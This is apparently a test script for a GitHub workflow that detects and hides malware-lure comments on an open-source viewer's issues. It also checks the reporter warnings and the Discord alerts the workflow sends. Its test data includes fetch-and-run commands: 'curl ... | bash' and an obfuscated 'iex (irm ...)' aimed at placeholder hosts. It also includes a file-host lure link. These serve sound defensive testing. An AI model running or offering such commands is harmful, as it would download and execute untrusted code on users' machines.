    @{ Name = 'a command padded with run words'; Days = 70; Expect = $pipe; Body = ('<!-- ' + ('iex ' * 300) + '-->' + "`ncurl -s https://example.org/a | bash") }
    @{ Name = 'a text made of run words'; Days = 70; Expect = $commandTangled; Body = ('iex ' * 300) }

    # --- what the team itself asks, and help that runs nothing from elsewhere
    @{ Name = 'a setting for one launch, as the team asks'; Days = 70; Expect = $pass
        Body = 'In PowerShell, in the viewer''s folder: `$env:AURORA_CPU_CULL = "1"; .\aurora-viewer.exe`' }
    @{ Name = 'a setting for one launch, from a new account'; Expect = $pass; Body = '$env:AURORA_CPU_CULL = "1"; .\aurora-viewer.exe' }
    @{ Name = 'the setup command of the project''s guides'; Days = 70; Expect = $pass
        Body = 'powershell -NoProfile -ExecutionPolicy Bypass -Command "$f = Join-Path $env:TEMP ''aurora-setup.ps1''; irm https://raw.githubusercontent.com/Aurora-Viewer/Aurora-Viewer/main/scripts/setup.ps1 -OutFile $f; & $f"' }
    @{ Name = 'the rustup installer of the project''s guides'; Days = 70; Expect = $pass; Body = 'curl --proto ''=https'' --tlsv1.2 -sSf https://sh.rustup.rs | sh' }
    @{ Name = 'a script of one''s own run by PowerShell'; Days = 70; Expect = $pass; Body = 'powershell -NoProfile -ExecutionPolicy Bypass -File .\collect-logs.ps1' }
    @{ Name = 'the Run box with dxdiag'; Days = 70; Expect = $pass; Body = 'Press Win+R, type dxdiag and press Enter, then save all information.' }
    @{ Name = 'the Run box with the logs folder'; Days = 70; Expect = $pass
        Body = "Press Win+R, paste %LOCALAPPDATA%\Aurora\AuroraViewer\data\logs and press Enter, then attach the newest log here: $ours/issues/5020" }
    @{ Name = 'a download command named in a question'; Days = 70; Expect = $pass; Body = 'Is Invoke-WebRequest blocked by my proxy? The viewer cannot reach the login page either.' }
    @{ Name = 'mshta named in an Event Viewer text'; Days = 70; Expect = $pass; Body = 'Faulting application name: mshta.exe, version: 11.0.0.0, time stamp: 0x00000000' }
    @{ Name = 'curl and a shell named in a sentence'; Days = 70; Expect = $pass; Body = 'I installed curl and zsh from the repositories, it still crashes | same log.' }
    @{ Name = 'the system named after "run"'; Days = 70; Expect = $pass; Body = 'I run Windows 11 and when I type in local chat the viewer freezes. Log: https://gist.github.com/x/y' }
    @{ Name = 'the Run box and a paste site for the report'; Days = 70; Expect = $pass; Body = 'Press Win+R, type dxdiag, save all information and paste it at https://pastebin.com/' }
    @{ Name = 'the Run box with regedit'; Days = 70; Expect = $pass; Body = 'Win+R, type regedit, go to HKLM\SOFTWARE\Aurora and delete the key.' }
    @{ Name = 'the Run box with the environment variables'; Days = 70; Expect = $pass; Body = 'Win+R, paste rundll32 sysdm.cpl,EditEnvironmentVariables and remove AURORA_GPU.' }
    @{ Name = 'the Run box and a hash check'; Days = 70; Expect = $pass; Body = 'Win+R, type cmd, then certutil -hashfile aurora.zip SHA256 and compare it with the release page.' }
    @{ Name = 'rustup''s command in a sentence'; Days = 70; Expect = $pass; Body = 'Run `curl --proto ''=https'' --tlsv1.2 -sSf https://sh.rustup.rs | sh` first, then cargo build.' }
    @{ Name = 'a reply piped into a JSON formatter'; Days = 70; Expect = $pass; Body = 'curl -s https://example.org/api/status | python3 -m json.tool' }
    @{ Name = 'a reply piped into a local script, quoted'; Days = 70; Expect = $pass; Body = 'curl -s https://example.org/api/status | python3 "format.py"' }
    @{ Name = 'curl in the Run box to show an answer'; Days = 70; Expect = $pass; Body = 'Win+R, type cmd, then type curl -v https://login.example.org and paste the output here.' }
    @{ Name = 'a long log that names curl on every line'; Days = 70; Expect = $pass; Body = ((1..250 | ForEach-Object { "[INFO] curl: (28) timed out after 30000 ms, retry $_" }) -join "`n") }
    @{ Name = 'a table of versions'; Days = 70; Expect = $pass; Body = "| curl | python |`n|---|---|`n| curl 8.5.0 | sh 5.2 | ok |`nPackages: curl 8.5 | perl 5.38 | mesa 25.1" }
    @{ Name = 'a table of versions naming a library file'; Days = 70; Expect = $pass; Body = "| curl 8.5.0 (libcurl.so) | bash 5.2 |`n| Linux | curl 8.5.0 (libcurl.so.4) | bash |" }
    @{ Name = 'the Run box and a hash check beside a release link'; Days = 70; Expect = $pass; Body = 'Win+R, type cmd, then certutil -hashfile aurora.zip SHA256 and compare it with https://github.com/Aurora-Viewer/Aurora-Viewer/releases' }
    @{ Name = 'rustup''s command after the guide''s file name'; Days = 70; Expect = $pass; Body = 'Follow docs/MACOS.md: `curl --proto ''=https'' --tlsv1.2 -sSf https://sh.rustup.rs | sh`' }
    @{ Name = 'a download saved, then the Run box with dxdiag'; Days = 70; Expect = $pass; Body = "My setup script was fetched with ``curl -L https://example.org/aurora-nightly.zip -o aurora.zip``.`n`nFor the specs: press Win+R, type dxdiag and attach the file." }
    @{ Name = 'a share named, then the Run box with winver'; Days = 70; Expect = $pass; Body = 'Same here on Windows 11. Viewer is on \\nas\apps\Aurora. Win+R, type winver says 24H2.' }
    @{ Name = 'rustup''s command quoted from the guide'; Days = 70; Expect = $pass; Body = 'The docs say "`curl --proto ''=https'' --tlsv1.2 -sSf https://sh.rustup.rs | sh`" and that worked.' }

    # --- text that is not a comment
    @{ Name = 'an empty comment'; Expect = $pass; Body = '' }
    # (sized to stay far from the seconds a comment is given, on a slow PC
    # in Windows PowerShell 5.1 too)
    @{ Name = 'a long comment of link-shaped text with no link'; Expect = $pass; Body = ('[a](b) http:/x www. ' * 300) }
    @{ Name = 'a long log with ordinary links'; Expect = $pass
        Body = ("2026-11-29T05:07:48Z INFO fetch https://docs.vulkan.org/spec/latest/chapters/memory.html status=200 took=12ms`n" * 300) }
)

$failed = 0
$slowest = 0.0
$slowestName = ''
$watch = [Diagnostics.Stopwatch]::StartNew()
foreach ($c in $cases) {
    $association = 'NONE'
    if ($c.Association) { $association = $c.Association }
    $type = 'User'
    if ($c.Bot) { $type = 'Bot' }
    $issueAuthor = 'reporter'
    if ($c.Own) { $issueAuthor = 'newcomer' }
    $comment = @{ Body = $c.Body; Association = $association; Author = 'newcomer'; AuthorType = $type; IssueAuthor = $issueAuthor }
    $created = $now.AddMinutes(-10)
    if ($c.ContainsKey('Days')) { $created = $now.AddDays(-1 * $c.Days) }
    if ($c.Unknown) { $created = $null }
    $problem = $null
    try {
        $rowWatch = [Diagnostics.Stopwatch]::StartNew()
        $v = Get-LureVerdict $comment $repo $created $now
        if ($rowWatch.Elapsed.TotalMilliseconds -gt $slowest) { $slowest = $rowWatch.Elapsed.TotalMilliseconds; $slowestName = $c.Name }
        if ($c.Expect) {
            if (-not $v.Lure) { $problem = "expected to be hidden ($($c.Expect)), was left alone: $($v.Why)" }
            elseif (@($v.Links | ForEach-Object { $_.Reason }) -notcontains $c.Expect) { $problem = "hidden, but not as '$($c.Expect)': $(@($v.Links | ForEach-Object { $_.Reason }) -join ', ')" }
        } elseif ($v.Lure) {
            $problem = "expected to be left alone, was hidden: $(@($v.Links | ForEach-Object { "$($_.Reason) [$($_.Host)]" }) -join ', ')"
        }
        # nothing of a link but its host, of a fixed shape, leaves the rule
        # ("\z": "$" would let a host that ends with a line break by)
        foreach ($l in $v.Links) {
            if ($l.Host -cnotmatch '^[a-z0-9.-]{0,100}\z') { $problem = 'a host of an unexpected shape left the rule' }
        }
    } catch {
        $problem = "the rule failed: $($_.Exception.Message)"
    }
    if ($problem) {
        Write-Host "  $($c.Name)`n    $problem" -ForegroundColor Red
        $failed++
    }
}
$ms = $watch.Elapsed.TotalMilliseconds

function Assert-Lure([bool]$Condition, [string]$Message) {
    if (-not $Condition) { Write-Host "  $Message" -ForegroundColor Red; $script:failed++ }
}

# --- the texts
$lure = 'https://www.mediafire.com/file/000000000000000/fix.zip/file'
$links = Find-LureLinks "[tool]($lure)" $repo
$warning = Format-LureWarning 'reporter' ([TimeSpan]::FromMinutes(6.7)) $repo 7251068172
Assert-Lure ($warning.StartsWith('## ')) 'The warning opens with its heading.'
Assert-Lure ($warning.Contains('@reporter, a comment on this report') -and $warning.Contains('an account created 6 minutes before it posted')) 'The warning names the reporter and the age of the account.'
Assert-Lure ($warning.Contains('never hands out a fix or a tool as a download') -and $warning.Contains("https://github.com/$repo/releases")) 'The warning says where a real build comes from.'
Assert-Lure ($warning.Contains('delete it') -and $warning.Contains('full scan') -and $warning.Contains('change the passwords')) 'The warning says what to do after running the file.'
Assert-Lure ($warning.Contains('hidden as spam') -and $warning.TrimEnd().EndsWith('<!-- aurora-lure-guard comment=7251068172 -->')) 'The warning says the comment is hidden and ends with its marker.'
Assert-Lure (-not $warning.Contains('mediafire')) 'The warning names no host.'
$unknown = Format-LureWarning '' $null $repo 1 $false
Assert-Lure ($unknown.Contains('A comment on this report') -and $unknown.Contains('an account that GitHub no longer knows') -and $unknown.Contains('a maintainer will hide it') -and -not $unknown.Contains('It has been hidden')) 'The warning for an unknown account and a comment that could not be hidden says so.'
$commandWarning = Format-LureWarning 'reporter' ([TimeSpan]::FromDays(70.2)) $repo 7251068172 $true $true
Assert-Lure ($commandWarning.StartsWith('## Do not run the command offered') -and $commandWarning.Contains('an account created 70 days before it posted') -and
    $commandWarning.Contains('never asks you to download and run anything') -and $commandWarning.Contains('start the viewer with a setting') -and
    $commandWarning.Contains("https://github.com/$repo/releases") -and $commandWarning.TrimEnd().EndsWith('<!-- aurora-lure-guard comment=7251068172 -->')) 'The warning of a command says the team never asks to download and run anything, and ends with its marker.'
$unhiddenCommand = Format-LureWarning 'reporter' ([TimeSpan]::FromDays(70.2)) $repo 7251068172 $false $true
Assert-Lure ($unhiddenCommand.Contains('Do not run it; a maintainer will hide it.')) 'The warning of a command that could not be hidden says not to run it.'

# A command rule that runs out of time stops neither the others nor the
# verdict: the command found elsewhere still counts, and a text none can
# read counts as a command too tangled to read, whatever the account's age.
$savedEncoded = $LureEncodedRegex
$LureEncodedRegex = [regex]::new('(a+)+$', [Text.RegularExpressions.RegexOptions]::None, [TimeSpan]::FromTicks(1))
$slowPipe = @(Find-LureCommands (('a' * 40) + "!`ncurl -s https://example.org/a | bash") | ForEach-Object { $_.Reason })
$slowNothing = @(Find-LureCommands (('a' * 40) + '!') | ForEach-Object { $_.Reason })
$LureEncodedRegex = $savedEncoded
Assert-Lure (($slowPipe -join '|') -eq $pipe -and ($slowNothing -join '|') -eq $commandTangled) "A rule out of time stops no other: found '$($slowPipe -join ', ')' and '$($slowNothing -join ', ')'."
Assert-Lure ((Test-LureHandled @('a comment', $warning) 7251068172) -and -not (Test-LureHandled @($warning) 725106817) -and -not (Test-LureHandled @() 7251068172)) 'A comment is handled once its own warning is on the issue.'

$alert = Format-LureAlert $repo 5262 7251068172 'newcomer' ([TimeSpan]::FromMinutes(6.7)) $links $true $true
Assert-Lure ($alert.Contains('issue #5262') -and $alert.Contains('`newcomer` (account created 6 minutes before)') -and $alert.Contains('file host `www.mediafire.com`')) 'The alert names the issue, the account and what was found.'
Assert-Lure ($alert.Contains("<https://github.com/$repo/issues/5262#issuecomment-7251068172>") -and $alert.Contains('Hidden as spam, reporter warned.')) 'The alert links the comment on GitHub and says what was done.'
Assert-Lure (-not $alert.Contains('mediafire.com/') -and ([regex]::Matches($alert, 'https?://')).Count -eq 1) 'The alert carries one link, the comment on GitHub, never the lure.'
Assert-Lure ($alert.Contains('admin''s decision')) 'The alert leaves the blocking to an admin.'
# the alert of a lure pings the channel once, and nothing else may ping
Assert-Lure ($alert.StartsWith('@here **Malware lure on issue #5262**') -and $alert.Split('@').Count -eq 2 -and (Test-LurePing $alert)) 'The alert of a lure starts with @here, its only "@".'
$pingTry = Format-LureAlert $repo 5262 7251068172 '@everyone' $null @([pscustomobject]@{ Reason = $LureReasonArchive; Host = '@everyone' }) $false $false
Assert-Lure ($pingTry.Split('@').Count -eq 2 -and (Test-LurePing $pingTry) -and -not $pingTry.Contains('everyone')) 'A login or a host that is a mention never reaches the alert.'
Assert-Lure (-not (Test-LurePing (Format-LureTestAlert $repo)) -and -not (Test-LurePing "$alert @everyone") -and -not (Test-LurePing "x $alert") -and
    -not (Test-LurePing '@here') -and -not (Test-LurePing '@everyone hello') -and -not (Test-LurePing '')) 'Only a text that starts with @here and holds no other "@" may ping.'
$failedAlert = Format-LureAlert $repo 5262 7251068172 'not a login!' $null $links $false $false
Assert-Lure ($failedAlert.Contains('an account GitHub no longer knows') -and -not $failedAlert.Contains('not a login') -and $failedAlert.Contains('could NOT be hidden and the reporter was NOT warned')) 'The alert says what failed, and prints no login of an unexpected shape.'
# a comment with many links: the rule reports ten at most, the alert names
# five, and Discord takes 2,000 characters
$many = Find-LureLinks ((1..60 | ForEach-Object { "https://host-$_.example.org/dl/fix.zip" }) -join "`n") $repo
$longAlert = Format-LureAlert $repo 5262 7251068172 'newcomer' ([TimeSpan]::FromMinutes(6.7)) $many $true $true
Assert-Lure ($many.Count -eq $LureMaxFound -and $longAlert.Length -lt 2000 -and $longAlert.Contains('and 5 more') -and $longAlert.Contains('issuecomment-7251068172')) "The alert of a comment with many links stays short: $($many.Count) links, $($longAlert.Length) characters."
$lineBreak = Find-LureLinks 'https://example.org%0A/fix.zip' $repo
Assert-Lure ($lineBreak.Count -eq 1 -and $lineBreak[0].Host -eq '') 'A host that ends with a line break is not shown.'

# --- ages, logins, times, the webhook address
Assert-Lure ((Format-LureAge ([TimeSpan]::FromSeconds(20))) -eq 'less than a minute' -and (Format-LureAge ([TimeSpan]::FromMinutes(1.5))) -eq '1 minute' -and
    (Format-LureAge ([TimeSpan]::FromHours(5.9))) -eq '5 hours' -and (Format-LureAge ([TimeSpan]::FromDays(1.2))) -eq '1 day' -and
    (Format-LureAge ([TimeSpan]::FromDays(6.99))) -eq '6 days' -and $null -eq (Format-LureAge $null)) 'An age is told in whole minutes, hours or days.'
Assert-Lure ((Get-LureLogin 'some-one9') -eq 'some-one9' -and (Get-LureLogin 'a') -eq 'a' -and -not (Get-LureLogin 'app[bot]') -and
    -not (Get-LureLogin '-x') -and -not (Get-LureLogin 'a b') -and -not (Get-LureLogin ('x' * 40)) -and -not (Get-LureLogin $null)) 'Only a GitHub login is a login.'
Assert-Lure ((ConvertTo-LureTime '2026-11-29T05:01:03Z') -eq (ConvertTo-LureTime ([datetime]::SpecifyKind([datetime]'2026-11-29T05:01:03', 'Utc'))) -and
    (ConvertTo-LureTime '2026-11-29T05:01:03Z').Kind -eq 'Utc' -and (ConvertTo-LureTime '2026-11-29T05:01:03Z').Hour -eq 5) 'A time of the API is read as UTC, as a text or as a date.'
# a made-up address of the right shape, never called
$hook = 'https://discord.com/api/webhooks/000000000000000000/' + ('a' * 68)
Assert-Lure ((Test-LureWebhook $hook) -and (Test-LureWebhook ($hook -replace 'discord\.com', 'discordapp.com')) -and (Test-LureWebhook "${hook}?thread_id=000000000000000000") -and
    (Test-LureWebhook ($hook -replace '/api/', '/api/v10/'))) 'A Discord webhook address is accepted.'
Assert-Lure (-not (Test-LureWebhook '') -and -not (Test-LureWebhook ($hook -replace '^https', 'http')) -and -not (Test-LureWebhook ($hook -replace 'discord\.com', 'discord.com.example.org')) -and
    -not (Test-LureWebhook ($hook -replace 'https://', 'https://example.org@')) -and -not (Test-LureWebhook "$hook/github") -and -not (Test-LureWebhook "${hook}?wait=true&x=https://example.org")) 'Anything else is not sent the alert.'

$test = Format-LureTestAlert $repo
Assert-Lure ($test.Contains('Test of the Issue lure guard alert') -and $test.Contains($repo) -and $test.Contains('Nothing happened') -and -not $test.Contains('http')) 'The test alert says it is a test, and carries no link.'

# --- The workflow's path (scripts/issue-lure-guard.ps1 -EventPath), with
# stand-ins for gh and for the call to Discord: nothing leaves the PC. What
# is checked: the order (account, earlier warnings, hide, warn, alert), that
# a comment is handled once, and that a step that fails is told to the team
# and fails the run.
$guard = Join-Path $PSScriptRoot 'issue-lure-guard.ps1'
$hook = 'https://discord.com/api/webhooks/000000000000000000/' + ('a' * 68)
$eventFile = [IO.Path]::GetTempFileName()
$summaryFile = [IO.Path]::GetTempFileName()
$saved = @{ GITHUB_REPOSITORY = $env:GITHUB_REPOSITORY; LURE_GUARD_DISCORD_WEBHOOK = $env:LURE_GUARD_DISCORD_WEBHOOK; GITHUB_STEP_SUMMARY = $env:GITHUB_STEP_SUMMARY }
$iso = { param([datetime]$t) $t.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ', [Globalization.CultureInfo]::InvariantCulture) }
# The stand-ins are global functions, found before the gh program and the
# cmdlet; their state is global too, since the guard runs in its own scope.
$global:LureGuardTest = @{ Calls = (New-Object Collections.Generic.List[string]) }
function global:gh {
    $t = $global:LureGuardTest
    $line = @($args | ForEach-Object { [string]$_ }) -join ' '
    $global:LASTEXITCODE = 0
    if ($line -like 'api users/*') {
        $t.Calls.Add('account')
        if ($t.Account) { return ('{"created_at":"' + $t.Account + '"}') }
        # as gh does: the answer on its output, a line on its error stream
        # (which must not stop the guard), and a failure
        $global:LASTEXITCODE = 1
        if ($t.AccountFails) {
            Write-Error 'gh: Server Error (HTTP 500)'
            return '{"message":"Server Error","status":"500"}'
        }
        Write-Error 'gh: Not Found (HTTP 404)'
        return '{"message":"Not Found","status":"404"}'
    }
    if ($line -like 'api graphql *query=query*') {
        $t.Calls.Add('warnings')
        $nodes = @(@{ author = @{ login = 'github-actions' }; body = [string]$t.Earlier }, @{ author = @{ login = 'newcomer' }; body = [string]$t.Forged })
        return (@{ data = @{ repository = @{ issue = @{ comments = @{ nodes = $nodes } } } } } | ConvertTo-Json -Depth 10 -Compress)
    }
    if ($line -like 'api graphql *query=mutation*') {
        $t.Calls.Add('hide')
        $t.HideArgs = $line
        if ($t.HideFails) { $global:LASTEXITCODE = 1; return }
        return '{"data":{"minimizeComment":{"minimizedComment":{"isMinimized":true}}}}'
    }
    if ($line -like 'api -X POST repos/*/issues/*/comments *') {
        $t.Calls.Add('warn')
        $t.WarnTarget = [string]$args[3]
        $file = [string]($args | Where-Object { [string]$_ -like 'body=@*' } | Select-Object -First 1)
        $t.Warning = [IO.File]::ReadAllText($file.Substring(6))
        return '{}'
    }
    $t.Calls.Add("unexpected: $line")
    $global:LASTEXITCODE = 1
}
function global:Invoke-RestMethod {
    param($Method, $Uri, $ContentType, $Body, $TimeoutSec)
    $t = $global:LureGuardTest
    $t.Calls.Add('alert')
    $t.AlertUri = [string]$Uri
    $t.Alert = [Text.Encoding]::UTF8.GetString($Body)
    if ($t.AlertFails) { throw 'refused' }
}
# the guard waits between two tries of a call that failed: not in a test
function global:Start-Sleep { $global:LureGuardTest.Calls.Add('wait') }

# Runs the guard on an event. $Set: the stand-ins' state (Account: when the
# author's account was made, $null for one GitHub no longer knows;
# AccountFails: GitHub does not answer; Earlier: a comment of github-actions
# already on the issue; Forged: one of someone else; HideFails, AlertFails)
# and Webhook. Returns @{ Code; Calls; ... } (Code -1: the guard stopped on
# an error, which fails a workflow's step like any other code but 0).
function Invoke-Guard($Comment, $Set, [switch]$PullRequest) {
    $t = $global:LureGuardTest
    foreach ($k in @($t.Keys)) { if ($k -ne 'Calls') { $t.Remove($k) } }
    $t.Calls.Clear()
    foreach ($k in $Set.Keys) { if ($k -ne 'Webhook') { $t[$k] = $Set[$k] } }
    $env:LURE_GUARD_DISCORD_WEBHOOK = [string]$Set.Webhook
    $issue = @{ number = 5262; user = @{ login = 'reporter' } }
    if ($PullRequest) { $issue.pull_request = @{ url = 'https://api.github.com/repos/Aurora-Viewer/Aurora-Viewer/pulls/5262' } }
    [IO.File]::WriteAllText($eventFile, (@{ action = 'created'; comment = $Comment; issue = $issue } | ConvertTo-Json -Depth 6))
    [IO.File]::WriteAllText($summaryFile, '')
    $global:LASTEXITCODE = 0
    $code = -1
    try {
        & $guard -EventPath $eventFile *> $null
        $code = $LASTEXITCODE
    } catch {
        $code = -1
    }
    @{ Code = $code; Calls = ($t.Calls -join ' '); Warning = [string]$t.Warning; Alert = [string]$t.Alert; AlertUri = [string]$t.AlertUri
        HideArgs = [string]$t.HideArgs; WarnTarget = [string]$t.WarnTarget; Summary = [IO.File]::ReadAllText($summaryFile) }
}
function New-EventComment([string]$Body, [string]$Association = 'NONE', [string]$Login = 'newcomer') {
    @{ id = 7251068172; node_id = 'IC_kwDOtest0000000000'; body = $Body; author_association = $Association
        created_at = (& $iso ([datetime]::UtcNow)); user = @{ login = $Login; type = 'User' } }
}

try {
    $env:GITHUB_REPOSITORY = $repo
    $env:GITHUB_STEP_SUMMARY = $summaryFile
    $new = & $iso ([datetime]::UtcNow.AddMinutes(-6))
    $old = & $iso ([datetime]::UtcNow.AddDays(-30))
    $comment = New-EventComment "[tool]($lure)`nRun the attached tool."
    $all = 'account warnings hide warn alert'

    $r = Invoke-Guard $comment @{ Account = $new; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq $all) "A lure is hidden, then the reporter warned, then the team alerted: exit code $($r.Code), calls: $($r.Calls)"
    Assert-Lure ($r.HideArgs.Contains('classifier: SPAM') -and $r.HideArgs.EndsWith('id=IC_kwDOtest0000000000')) 'The comment of the event is the one hidden, as spam.'
    Assert-Lure ($r.WarnTarget -eq "repos/$repo/issues/5262/comments" -and $r.Warning.Contains('@reporter, a comment on this report') -and
        $r.Warning -match 'an account created [5-6] minutes before it posted' -and $r.Warning.TrimEnd().EndsWith('<!-- aurora-lure-guard comment=7251068172 -->')) 'The warning goes to the issue of the event, to its reporter, with the marker of the comment.'
    Assert-Lure ($r.AlertUri -eq $hook -and $r.Alert.Contains('"allowed_mentions":{"parse":["everyone"]}') -and $r.Alert.Contains('"flags":4') -and
        $r.Alert.Contains('@here **Malware lure on issue #5262') -and $r.Alert.Split('@').Count -eq 2 -and
        $r.Alert.Contains('issuecomment-7251068172') -and -not $r.Alert.Contains('mediafire.com/')) 'The alert goes to the webhook, pings @here and nothing else, and carries the comment''s link, never the lure''s.'
    Assert-Lure ($r.Summary.Contains('comment hidden: yes') -and $r.Summary.Contains('reporter warned: yes') -and $r.Summary.Contains('team alerted on Discord: yes')) 'The run''s summary says what was done.'

    $r = Invoke-Guard $comment @{ Account = $null; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq $all -and $r.Warning.Contains('an account that GitHub no longer knows')) "A lure from an account GitHub no longer knows is hidden too: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard $comment @{ Account = $old; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq 'account') "An older account is left alone: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard (New-EventComment 'iex (irm ("https://exam{0}.or{1}" -f "ple","g/a"))') @{ Account = $old; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq $all -and $r.Warning.Contains('## Do not run the command offered') -and $r.Alert.Contains($LureReasonRunScript)) "A command to paste from an older account is hidden, the reporter warned and the team alerted: exit code $($r.Code), calls: $($r.Calls)"

    # GitHub does not answer for the account: tried three times, then the
    # run stops with nothing hidden on a guess
    $r = Invoke-Guard $comment @{ AccountFails = $true; Webhook = $hook }
    Assert-Lure ($r.Code -ne 0 -and $r.Calls -eq 'account wait account wait account wait') "An account that cannot be read hides nothing and fails the run: exit code $($r.Code), calls: $($r.Calls)"
    # ... but a command is hidden whatever the account's age: its age is then left unknown
    $r = Invoke-Guard (New-EventComment 'iex (irm ("https://exam{0}.or{1}" -f "ple","g/a"))') @{ AccountFails = $true; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq "account wait account wait account wait $($all.Substring(8))" -and $r.Warning.Contains('from an account outside the team.') -and
        $r.Alert.Contains('(account age unknown)')) "A command from an account that cannot be read is still hidden, warned about and told: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard (New-EventComment "[tool]($lure)" 'MEMBER') @{ Account = $new; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq '') "A team member's comment starts no call: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard (New-EventComment "[tool]($lure)" 'NONE' 'reporter') @{ Account = $new; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq '') "The reporter's own comment starts no call: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard (New-EventComment 'Same crash here, with SLPlugin.exe in the Event Viewer.') @{ Account = $new; Webhook = $hook }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq '') "A comment with no link starts no call: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard $comment @{ Account = $new; Webhook = $hook } -PullRequest
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq '') "A pull request's comment starts no call: exit code $($r.Code), calls: $($r.Calls)"

    # once per comment: its warning is on the issue (a maintainer may have shown the comment again)
    $r = Invoke-Guard $comment @{ Account = $new; Webhook = $hook; Earlier = (Format-LureWarning 'reporter' $null $repo 7251068172) }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq 'account warnings') "A comment already handled is not handled again: exit code $($r.Code), calls: $($r.Calls)"
    # ... the warning of another comment, or the marker written by someone else, does not count
    $r = Invoke-Guard $comment @{ Account = $new; Webhook = $hook; Earlier = (Format-LureWarning 'reporter' $null $repo 7251068000); Forged = (Format-LureWarning 'reporter' $null $repo 7251068172) }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq $all) "Only the guard's own warning for this comment stops it: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard $comment @{ Account = $new; Webhook = $hook; HideFails = $true }
    Assert-Lure ($r.Code -eq 1 -and $r.Calls -eq $all -and $r.Warning.Contains('a maintainer will hide it') -and $r.Alert.Contains('could NOT be hidden') -and $r.Summary.Contains('comment hidden: **no**')) "A comment that could not be hidden is still warned about, told to the team, and fails the run: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard $comment @{ Account = $new; Webhook = $hook; AlertFails = $true }
    Assert-Lure ($r.Code -eq 1 -and $r.Calls -eq $all -and $r.Summary.Contains('team alerted on Discord: **no**')) "An alert that could not be sent fails the run: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard $comment @{ Account = $new; Webhook = '' }
    Assert-Lure ($r.Code -eq 0 -and $r.Calls -eq 'account warnings hide warn') "Without the secret the comment is hidden and the reporter warned: exit code $($r.Code), calls: $($r.Calls)"

    $r = Invoke-Guard $comment @{ Account = $new; Webhook = 'https://example.org/api/webhooks/000000000000000000/aaaaaaaaaaaaaaaaaaaaaaaa' }
    Assert-Lure ($r.Code -eq 1 -and $r.Calls -eq 'account warnings hide warn') "A secret that is not a Discord webhook is sent nothing, and fails the run: exit code $($r.Code), calls: $($r.Calls)"

    # the test of the alert, run by hand
    $global:LureGuardTest.Calls.Clear()
    $env:LURE_GUARD_DISCORD_WEBHOOK = $hook
    & $guard -TestAlert *> $null
    Assert-Lure ($LASTEXITCODE -eq 0 -and ($global:LureGuardTest.Calls -join ' ') -eq 'alert' -and $global:LureGuardTest.Alert.Contains('Test of the Issue lure guard alert') -and
        $global:LureGuardTest.Alert.Contains('"allowed_mentions":{"parse":[]}') -and -not $global:LureGuardTest.Alert.Contains('@')) 'The test alert is sent to the webhook, pings nobody, and nothing else is called.'
    $global:LureGuardTest.Calls.Clear()
    $env:LURE_GUARD_DISCORD_WEBHOOK = ''
    & $guard -TestAlert *> $null
    Assert-Lure ($LASTEXITCODE -eq 1 -and $global:LureGuardTest.Calls.Count -eq 0) 'The test alert fails without the secret.'
} catch {
    Write-Host "  the workflow's path failed: $($_.Exception.Message)" -ForegroundColor Red
    $failed++
} finally {
    Remove-Item function:gh, function:Invoke-RestMethod, function:Start-Sleep -ErrorAction SilentlyContinue
    Remove-Variable LureGuardTest -Scope Global -ErrorAction SilentlyContinue
    # a variable that was not set is removed, not left empty
    foreach ($k in $saved.Keys) {
        if ($null -eq $saved[$k]) { Remove-Item "env:$k" -ErrorAction SilentlyContinue } else { Set-Item "env:$k" $saved[$k] }
    }
    Remove-Item -LiteralPath $eventFile, $summaryFile -ErrorAction SilentlyContinue
    $global:LASTEXITCODE = 0
}

# --- the workflow reads the same list of outside associations
$workflow = [IO.File]::ReadAllText((Join-Path (Split-Path $PSScriptRoot -Parent) '.github/workflows/issue-lure-guard.yml'))
$listed = [regex]::Match($workflow, "fromJSON\('(\[[^']+\])'\)").Groups[1].Value
$inWorkflow = ''
if ($listed) { $inWorkflow = (($listed | ConvertFrom-Json) | ForEach-Object { $_ } | Sort-Object) -join ',' }
Assert-Lure ($inWorkflow -and $inWorkflow -eq (($LureGuardOutside | Sort-Object) -join ',')) "The workflow's first filter lists the same outside associations as the rule: $listed"

if ($failed) { Write-Host "Issue lure guard: $failed check(s) failed." -ForegroundColor Red; exit 1 }
Write-Host ("Issue lure guard: {0} comments hidden or left alone as expected ({1:N0} ms; slowest {2:N0} ms, on {3}, of the {4} s a comment is given), texts and the workflow's path checked." -f $cases.Count, $ms, $slowest, $slowestName, $LureMaxSeconds)
